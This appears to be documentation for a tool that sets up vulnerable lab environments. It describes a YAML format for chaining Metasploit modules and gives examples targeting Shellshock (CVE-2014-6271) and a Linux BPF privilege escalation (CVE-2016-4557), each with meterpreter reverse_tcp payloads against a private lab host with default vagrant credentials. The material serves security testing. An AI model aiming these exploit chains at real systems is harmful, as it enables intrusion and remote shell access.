# Overview
A configuration of attack environment is described in a 
[YAML](https://en.wikipedia.org/wiki/YAML) file.


***
# Default host configuration
* defult username: vagrant
* Password of defult user: vagrant
* IP address: 192.168.33.10


***
# Modules
|Module|Essential|Value|Description|
|:-------:|:-------:|:--:|:--------|
|cve|yes|CVE ID|The vulnerability, as CVE ID, to be configured and tested.|
|metasploit_module|yes|-|A list of the Metasploit modules.|


## metasploit_module
|Parameter|Essential|Value|Description|
|:-------:|:-------:|:--:|:----------|
|module_type|yes|{auxiliary, exploit, payload, post, encoder, nop}|Type of the Metasploit module.|
|module_name|yes|string|Name of the Metasploit module.|
|option|no|-|A list of name-value pairs for Metasploit module options.|


### Restrictions
- The `module_type` of the last Metasploit module must be `exploit`.



***

# Examples
~~~
# CVE-2016-4557
metasploit_module:
  - module_type: auxiliary
    module_name: auxiliary/scanner/ssh/ssh_login
    options:
      - name: RHOSTS
        var: 192.168.33.10
      - name: USERNAME
        var: vagrant
      - name: PASSWORD
        var: vagrant
  - module_type: exploit
    module_name: exploit/linux/local/bpf_priv_esc
    options:
      - name: VERBOSE
        var: true
      - name: SESSION
        var: 1
      - name: PAYLOAD
        var: linux/x64/meterpreter/reverse_tcp
~~~

~~~
# CVE-2014-6271
metasploit_module:
  - module_type: exploit
    module_name: exploit/multi/http/apache_mod_cgi_bash_env_exec
    options:
      - name: RHOST
        var: 192.168.33.10
      - name: TARGETURI
        var: http://192.168.33.10/cgi-bin/test.cgi
      - name: PAYLOAD
        var: linux/x86/meterpreter/reverse_tcp
~~~


<img width="576" alt="2018-12-14 16 21 48" src="https://user-images.githubusercontent.com/19908215/49989062-64825e00-ffbc-11e8-917b-87c22bfcd419.png">

